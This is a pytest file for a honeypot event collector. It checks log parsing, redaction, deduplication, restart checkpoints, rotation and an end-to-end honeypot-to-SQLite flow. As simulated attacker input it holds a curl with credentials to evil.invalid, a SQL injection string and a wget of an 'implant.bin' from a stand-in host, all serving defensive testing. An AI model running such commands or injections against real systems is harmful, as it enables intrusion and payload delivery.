"""Tests for Phase 3 collector: bad lines, restarts, rotation, and end-to-end flow."""

from __future__ import annotations

import asyncio
import json
from pathlib import Path

import asyncssh
import pytest
from fastapi.testclient import TestClient

from collector.log_collector import LogCollector
from collector.schema import SentinelEvent, ServiceName
from config import SentinelSettings
from honeypots.common import HoneypotEventLogger
from honeypots.fake_api import create_fake_api_app
from honeypots.http_login import create_http_login_app
from honeypots.ssh_honeypot import start_ssh_honeypot
from storage.sqlite_store import SQLiteEventStore


def _valid_line(event_id: str, raw_input: str = "whoami") -> str:
    ev = SentinelEvent(
        event_id=event_id,
        source_ip="127.0.0.1",
        service=ServiceName.SSH,
        event_type="ssh_command_input",
        session_id="sess-test",
        raw_input=raw_input,
        metadata={"note": "ok"},
    )
    return ev.model_dump_json()


def test_collector_skips_bad_lines_redacts_and_deduplicates(tmp_path: Path) -> None:
    """Collector skips malformed JSON/schema lines, applies redaction, and deduplicates."""
    log_path = tmp_path / "logs" / "events.jsonl"
    log_path.parent.mkdir(parents=True, exist_ok=True)
    db_path = tmp_path / "storage" / "sentinel.db"

    bad_schema_line = json.dumps({"event_id": "bad1", "service": "invalid_svc"})
    lines = [
        _valid_line("evt-1", "uname -a"),
        "{corrupt-json-line",
        bad_schema_line,
        _valid_line("evt-2", "curl https://u:UnredactedSecret77@evil.invalid/x"),
        _valid_line("evt-1", "uname -a"),  # Duplicate event_id in log
        "",
    ]
    log_path.write_text("\n".join(lines) + "\n", encoding="utf-8")

    store = SQLiteEventStore(db_path)
    collector = LogCollector(log_path=log_path, store=store)
    stats = collector.collect_once()

    assert stats.lines_read == 5
    assert stats.bad_lines_skipped == 2
    assert stats.events_inserted == 2
    assert stats.duplicates_skipped == 1
    assert stats.redactions_applied == 1

    stored = store.get_event_by_id("evt-2")
    assert stored is not None
    assert "UnredactedSecret77" not in stored.raw_input
    assert "[REDACTED len=" in stored.raw_input


def test_collector_survives_restarts_without_loss_or_duplicates(tmp_path: Path) -> None:
    """New collector instances resume from checkpoint across restarts cleanly."""
    log_path = tmp_path / "logs" / "events.jsonl"
    log_path.parent.mkdir(parents=True, exist_ok=True)
    db_path = tmp_path / "storage" / "sentinel.db"

    log_path.write_text(_valid_line("evt-r1", "id") + "\n", encoding="utf-8")

    store1 = SQLiteEventStore(db_path)
    collector1 = LogCollector(log_path=log_path, store=store1)
    s1 = collector1.collect_once()
    assert s1.events_inserted == 1

    # Append more events while collector is "stopped", then instantiate fresh store/collector.
    with log_path.open("a", encoding="utf-8") as handle:
        handle.write(_valid_line("evt-r2", "pwd") + "\n")
        handle.write(_valid_line("evt-r3", "ls") + "\n")

    store2 = SQLiteEventStore(db_path)
    collector2 = LogCollector(log_path=log_path, store=store2)
    s2 = collector2.collect_once()
    assert s2.lines_read == 2
    assert s2.events_inserted == 2
    assert s2.duplicates_skipped == 0
    assert store2.count_events() == 3

    # Re-running with no new lines reads zero lines and inserts nothing.
    s3 = collector2.collect_once()
    assert s3.lines_read == 0
    assert s3.events_inserted == 0


def test_collector_handles_log_rotation_without_losing_events(tmp_path: Path) -> None:
    """Events written just before and after rotation are all collected once."""
    log_path = tmp_path / "logs" / "events.jsonl"
    db_path = tmp_path / "storage" / "sentinel.db"

    logger = HoneypotEventLogger(
        log_path=log_path,
        max_file_bytes=1200,
        max_backups=3,
    )
    store = SQLiteEventStore(db_path)
    collector = LogCollector(log_path=log_path, store=store, max_backups=3)

    # Batch 1: write 2 events and collect halfway.
    e1 = logger.emit(
        source_ip="127.0.0.1",
        service=ServiceName.SSH,
        event_type="ssh_command_input",
        session_id="rot-1",
        raw_input="whoami " + ("A" * 100),
    )
    e2 = logger.emit(
        source_ip="127.0.0.1",
        service=ServiceName.SSH,
        event_type="ssh_command_input",
        session_id="rot-1",
        raw_input="id " + ("B" * 100),
    )
    assert e1 is not None and e2 is not None
    assert collector.collect_once().events_inserted == 2

    # Batch 2: emit 8 events so event 3 stays on the old file's tail and .1/.2 rotate cleanly.
    expected_ids = {e1.event_id, e2.event_id}
    for i in range(8):
        ev = logger.emit(
            source_ip="127.0.0.1",
            service=ServiceName.API,
            event_type="api_scan_probe",
            session_id=f"rot-batch-{i}",
            raw_input=f"GET /probe/{i}/" + ("C" * 120),
        )
        assert ev is not None
        expected_ids.add(ev.event_id)

    assert (tmp_path / "logs" / "events.jsonl.1").exists()
    assert (tmp_path / "logs" / "events.jsonl.2").exists()

    # Restarted collector picks up tail of rotated file(s) + new active file.
    restarted_collector = LogCollector(
        log_path=log_path, store=SQLiteEventStore(db_path), max_backups=3
    )
    restarted_collector.collect_once()

    stored_events = store.list_events(limit=100)
    stored_ids = {ev.event_id for ev in stored_events}
    assert stored_ids == expected_ids
    assert len(stored_events) == len(expected_ids)


@pytest.mark.anyio
async def test_end_to_end_honeypots_to_collector_to_sqlite_search(
    tmp_path: Path,
) -> None:
    """End-to-end: live honeypots -> events.jsonl -> collector -> SQLite FTS5 query."""
    log_path = tmp_path / "logs" / "events.jsonl"
    db_path = tmp_path / "storage" / "sentinel.db"
    settings = SentinelSettings(
        _env_file=None,
        logs_dir=tmp_path / "logs",
        sqlite_db_path=db_path,
        ssh_honeypot_port=22224,
        ssh_session_timeout_seconds=10,
    )
    logger = HoneypotEventLogger.from_settings(settings)
    http_client = TestClient(create_http_login_app(settings, logger))
    api_client = TestClient(create_fake_api_app(settings, logger))
    ssh_server = await start_ssh_honeypot(settings, logger)

    decoy = settings.dummy_accounts[0]
    secret_pw = "E2E_TopSecretPassword_999"

    try:
        http_client.post(
            "/login",
            data={"username": "admin", "password": secret_pw},
            headers={"User-Agent": "E2EScanner/1.0"},
        )
        api_client.get("/api/v1/users", params={"id": "1' OR '1'='1"})
        async with asyncssh.connect(
            "127.0.0.1",
            port=settings.ssh_honeypot_port,
            username=decoy.username,
            password=decoy.password,
            known_hosts=None,
        ) as conn:
            await conn.run("wget http://e2e.invalid/implant.bin")
    finally:
        ssh_server.close()
        await ssh_server.wait_closed()

    collector = LogCollector.from_settings(settings)
    stats = collector.collect_once()
    assert stats.bad_lines_skipped == 0
    assert stats.events_inserted >= 5

    store = SQLiteEventStore(db_path)
    ssh_hits = store.search_events("implant", service=ServiceName.SSH)
    assert len(ssh_hits) == 1
    assert "wget http://e2e.invalid/implant.bin" in ssh_hits[0].raw_input

    http_events = store.filter_events(service=ServiceName.HTTP_LOGIN)
    assert len(http_events) == 1
    assert secret_pw not in http_events[0].raw_input
    assert decoy.password not in str(store.list_events(limit=50))
